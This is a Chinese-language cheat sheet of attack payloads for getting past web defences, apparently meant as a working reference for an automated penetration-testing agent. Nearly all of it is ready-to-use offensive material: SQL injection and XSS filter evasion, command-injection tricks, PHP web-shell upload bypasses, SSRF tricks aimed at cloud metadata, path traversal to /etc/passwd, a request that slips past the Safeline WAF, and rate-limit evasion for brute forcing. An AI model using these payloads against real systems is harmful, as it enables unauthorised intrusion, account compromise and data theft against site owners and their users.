# 绕过速查：WAF / 过滤 / CSP / 速率限制

> 当你的 payload 被拦截时查这个文件。按"被什么拦了"索引，不是按漏洞类型。
> 试到感觉绕不过就记录 memory.md 换个思路，有时候换攻击面比死磕更有用。

---

## 一、WAF 绕过（通用）

### 1.1 空格替代

```
被过滤: 空格 (0x20)
替代方案（按成功率排序）:
  /**/     # MySQL 注释
  %09      # Tab
  %0a      # 换行
  %0d      # 回车
  %0c      # 换页
  %a0      # 不间断空格
  ()       # 括号
  ``       # 反引号（MySQL）
  +        # URL 编码空格
```

### 1.2 关键字绕过

```
被过滤: SELECT, UNION, FROM, WHERE 等
绕过方式:

大小写:
  SeLeCt  UniOn  FrOm  WhErE

注释内联 (MySQL):
  /*!50000Select*/ /*!50000Union*/ /*!50000Select*/

双写:
  SELSELECTECT  UNIUNIONON  WHERWHEREE

空字节:
  SEL%00ECT  UNI%00ON

编码:
  SEL<>ECT  UN/**/ION

HTTP 参数污染:
  id=1&id=2  → 不同 WAF/中间件取第一个/最后一个/合并

分块传输:
  Transfer-Encoding: chunked → 将 payload 拆分到多个 chunk

管线化:
  HTTP Pipelining → 发送多个请求在一个连接中
```

### 1.3 过滤函数绕过

**MySQL**:
```
被过滤  →  替换方案
SUBSTRING  → SUBSTR, MID(), LEFT(), RIGHT()
CONCAT     → CONCAT_WS(), || (如果 PIPES_AS_CONCAT 开启)
SLEEP      → BENCHMARK(5000000,ENCODE('a','b'))
information_schema  → sys.schema_auto_increment_columns
                      → 无表名注入（报错回显表名）
```

**命令执行**:
```
被过滤  →  替换方案（Linux）
cat   → tac, head, tail, more, less, nl, od, xxd, sed, awk
空格  → ${IFS}, $IFS$9, {cmd,args}, <>, <-->
/     → ${HOME:0:1}
whoami → who$()ami, who""ami, `echo d2hvYW1p|base64 -d`
```

**XSS 关键字**:
```
被过滤      →  替换方案
<script>    → <img src=x onerror=...>  <svg onload=...>
alert()     → confirm()  prompt()  eval()
document    → window['docu'+'ment']  top['document']
cookie      → document['coo'+'kie']
(           → &#x28;  ` 反引号
```

### 1.4 编码绕过

```
URL 编码:       %27 → ' (单引号)
双 URL 编码:    %2527 → %27 → ' (绕过只解码一次的 WAF)
Unicode 编码:   ' → ' (JavaScript 上下文)
HTML 实体:      &#x27; → ' (HTML 上下文)
Base64:         Jw== → ' (某些场景)
Hex:            0x27 → '
Double URL:     %2527 → '
UTF-16:         \x00' (Null Byte 前缀绕过)
UTF-7:          +ACc- (旧版 IE)
```

---

## 二、按防御类型索引

### 2.1 文件上传绕过

```
被拦截的原因 → 绕过方法

前端验证:
  → 改 JS / 直接用 Burp 重放 / 删除 onchange 事件

扩展名黑名单:
  → .php3 .php5 .phtml .phar .pht .php7
  → .Php .PHP（大小写）
  → .pphphp（双写）
  → .php.（末尾点）
  → .php .（末尾空格）
  → .php::$DATA（NTFS）
  → .php%00.jpg（Null截断）
  → .php%0a（换行 CVE-2017-15715）

Content-Type 检查:
  → image/jpeg  image/gif  image/png  application/octet-stream

文件头 Magic Number 检查:
  → GIF89a (47 49 46 38 39 61)
  → \xFF\xD8\xFF\xE0 (JPEG)
  → \x89\x50\x4E\x47 (PNG)

内容检测（检测到了 PHP 函数）:
  → 去掉函数名 → eval → $a(...
  → 从外部加载: <?php include $_GET['f']; ?>
  → 编码: <?php eval(base64_decode($_POST['c'])); ?>

二次渲染:
  → 找到渲染后保留的区域 → GIF: 在注释区 / JPEG: 在 EXIF
```

### 2.2 SSRF 限制绕过

```
被过滤: 127.0.0.1 / localhost / 内网 IP
绕过:
  → 十进制: 2130706433
  → 十六进制: 0x7f000001
  → 八进制: 0177.0.0.01
  → 短 IP: 127.1
  → IPv6: [::ffff:127.0.0.1] / [::1]
  → DNS Rebinding → rbndr.us
  → 302 跳转
  → URL 解析混淆: http://expected.com@127.0.0.1/

被过滤: 169.254.169.254 (云元数据)
绕过:
  → 十进制: 2852039166
  → 十六进制: 0xa9fea9fe
  → DNS Rebinding
```

### 2.3 路径遍历过滤绕过

```
被过滤: ../
绕过:
  → ....//  ....\/  (路径规范化先去掉单层 ../)
  → %2e%2e%2f
  → %252e%252e%252f  (双编码)
  → %c0%ae%c0%ae%c0%af  (UTF-8 超长编码)
  → ..%252f  (混合编码)
  → ..;/
  → 绝对路径: /etc/passwd
  → file:///etc/passwd
```

### 2.4 SQLi 过滤绕过

```
被过滤: 单引号
绕过:
  → 数字型注入（不需要引号）
  → \" 双引号 (MSSQL)
  → CHAR(39) 函数构造
  → 0x27 十六进制

被过滤: AND / OR
绕过:
  → && / || (MySQL)
  → AnD / OoR（大小写）
  → && / ||

被过滤: = (等号)
绕过:
  → LIKE, REGEXP, BETWEEN, IN, >, <
  → id=1 AND 1（不比较，直接拼）

被过滤: UNION SELECT
绕过:
  → UNION ALL SELECT
  → /*!50000Union*/ /*!50000Select*/

被过滤: information_schema
绕过:
  → sys.schema_auto_increment_columns (MySQL)
  → sys.x$schema_flattened_keys
  → 无表名注入 (报错回显数据库名+表名)
```

### 2.5 长亭雷池（Safeline）WAF 绕过

> 雷池是语义分析型 WAF，不靠正则匹配，而是做词法→语法→语义三层分析。
> 绕过核心思路：**让 WAF 把 SQL 注入误判为无害语法，或误判为文件上传。**
> 来源：xz.aliyun.com/news/92168，测试版本 9.3.5

**OR vs || 语义差异：**

```
1 OR 1=1          → 拦截（识别为 SQL 注入）
1 || 1=1          → 放行（WAF 判定为字符串拼接，无害）
1 || length(user())=1  → 拦截（检测到函数调用则升级为注入）
```

**运算符 Fuzz（`1' [OP] 1=1#`）：**

| 拦截 | 放行 |
|------|------|
| XOR, OR, AND, BETWEEN | `+` `-` `*` `/` `DIV` `%` `MOD` `=` `<=>` `<>` `!=` `>` `<` `>=` `<=` `\|\|` `&&` `NOT` `!` `&` `\|` `^` `~` `<<` `>>` `:=` `IN()` `LIKE` `REGEXP` |

**函数 Fuzz（`1'/if(条件,分支1,分支2)#`）：**

| 类型 | 放行 | 拦截 |
|------|------|------|
| 条件 | `length(user())=1` | `length(database())=1` |
| 延时 | — | `sleep()`, `(select sleep())`, `BENCHMARK()` |
| 布尔 | `cot(0)`, `pow(1,1)` | `exp(1)` |
| 报错 | `extractvalue(1, USER())` | `extractvalue(1, concat(user()))` |
| 替代concat | `LPAD(USER(),20,'~')` | `concat()` |

**Content-Type 混淆（绕过 SQLi 检测）：**

```
原理: 双 Content-Type 头 → WAF 看第二个(multipart)判定为文件上传跳过SQLi检测
      Tomcat 看第一个(urlencoded)按普通表单解析

完整 Payload:
POST /path HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXYZ

正常参数=值&w=------
Content-Disposition:[SQLI_PAYLOAD]

条件: ①Content-Type含multipart/form-data ②请求体含------和Content-Disposition:且不在同一行
```

**垃圾字符填充：** POST 中新增无效参数填入大量干扰字符，增加 WAF 解析负担。

---

## 三、速率限制绕过

```
429 Too Many Requests:

方法1: 轮换 IP 头
  X-Forwarded-For: <random_ip>
  X-Real-IP: <random_ip>

方法2: 轮换 User-Agent

方法3: 轮换账号/Cookie
  注册多个账号 → 用不同 Session 轮流爆破

方法4: 请求方法切换
  GET /api/user/1 → POST /api/user/1 → 不同端点可能不同限流

方法5: 参数干扰
  /api/user?id=1&id=2&id=3... → 添加无意义参数绕过限流 key

方法6: API 版本切换
  /api/v2/ → /api/v1/ → 不同版本独立限流

方法7: 慢速爆破
  比限流阈值低 20% → 持续产出不触发 429
```

---

## 四、403 绕过（访问被拒）

> 403 ≠ 没有漏洞。很多鉴权实现只在特定条件下生效，绕过它。

### 4.1 路径绕过

```
原始请求: GET /admin → 403

路径变形（按成功率排序）:
  /admin/         ← 多加斜杠
  /ADMIN          ← 大小写
  /admin;/        ← 分号（Tomcat/Spring）
  /admin..;/      ← Spring 路径规范化绕过
  /admin%2f       ← URL编码斜杠
  /admin%2e       ← URL编码点
  /admin%20       ← 末尾空格
  /admin.         ← 末尾点
  /admin.json     ← 加后缀（Spring）
  /admin.html     ← 加后缀
  /admin/..;/     ← Spring 路径穿越回到原路径
  /;/admin        ← 分号前缀
  /%2e/admin      ← URL编码点+路径

方法切换:
  GET /admin → 403
  POST /admin → 200? (有些鉴权只挡GET)
  PUT /admin → 200?
  PATCH /admin → 200?
  OPTIONS /admin → 200? (CORS预检不鉴权)
  HEAD /admin → 200? (HEAD响应不带body,鉴权可能跳过)
```

### 4.2 Header 绕过

```
IP白名单绕过（伪造来源IP）:
  X-Forwarded-For: 127.0.0.1
  X-Real-IP: 127.0.0.1
  X-Originating-IP: 127.0.0.1
  X-Remote-IP: 127.0.0.1
  X-Client-IP: 127.0.0.1
  X-Forwarded-Host: localhost
  X-Host: 127.0.0.1
  Forwarded: for=127.0.0.1
  X-Forwarded-For: localhost
  X-Forwarded-For: 10.0.0.1 (内网IP)
  X-Forwarded-For: 192.168.1.1 (内网IP)
  Client-IP: 127.0.0.1

URL覆写头（Servlet/反向代理层）:
  X-Original-URL: /admin         ← 有些反向代理用这个覆盖原始URL
  X-Rewrite-URL: /admin          ← URL重写 → 鉴权用原始URL,路由用覆写URL
  X-Custom-IP-Authorization: 127.0.0.1

Referer头:
  Referer: https://admin.example.com/  ← 假装来自管理页面
  Referer: https://target.com/admin/   ← 假装来自内部
```

### 4.3 参数绕过

```
添加管理员参数:
  GET /api/users → 403
  GET /api/users?admin=true → 200
  GET /api/users?role=admin → 200
  GET /api/users?debug=true → 200
  GET /api/users?internal=true → 200

参数污染:
  GET /admin?user → 403
  GET /admin?user=admin → 200
  GET /admin?user=admin&user=guest → 200 (有些框架取第一个值)

版本/格式切换:
  /api/v2/users → 403
  /api/v1/users → 200 (旧版忘了加鉴权)
  /api/users.json → 403
  /api/users.xml → 200 (不同格式不同鉴权)
```

### 4.4 403 决策流程

```
遇到 403:
  ├─ 1. 路径变形 → 哪个生效了？
  ├─ 2. Header绕过 → IP白名单在生效？
  ├─ 3. 方法切换 (POST/PUT/OPTIONS) → 方法限制？
  ├─ 4. 参数添加 → 鉴权逻辑有参数触发？
  └─ 5. 感觉绕不过了 → 记录到 memory.md → 换目标，以后有新信息再回来
```

---

## 五、CSP 绕过思路

```
被限制: script-src 'self'
绕过:
  → JSONP 端点: <script src="/api/jsonp?callback=alert(1)">
  → AngularJS: <div ng-app ng-csp> → 在某些配置下可执行
  → 自托管的用户内容: /uploads/user.js → 上传 JS 到同源

被限制: default-src 'none'
绕过:
  → 寻找遗漏的 CSP 配置项（base-uri, form-action, frame-ancestors）

被限制: script-src 'nonce-xxx'
绕过:
  → DOM XSS: 如果 HTML 注入在 nonce script 之前 → 不适用
  → dangling markup: 劫持后续 script 的内容
```

---

## 六、绕过失败后的处理

```
试到没招了 → 记录到 memory.md:
  "尝试了 [列举试过的方式] 绕过 [防御名称]，全部失败。
  防御推测：[描述你理解到的防御机制]
  下一步：[换攻击面，有新信息再回来]"

不无限死磕，不盲目切换 —— 自己判断这是死胡同还是只差一层纸
```

---

*绕过技巧来源: WooYun 88,636 案例中的 WAF 绕过实战记录*
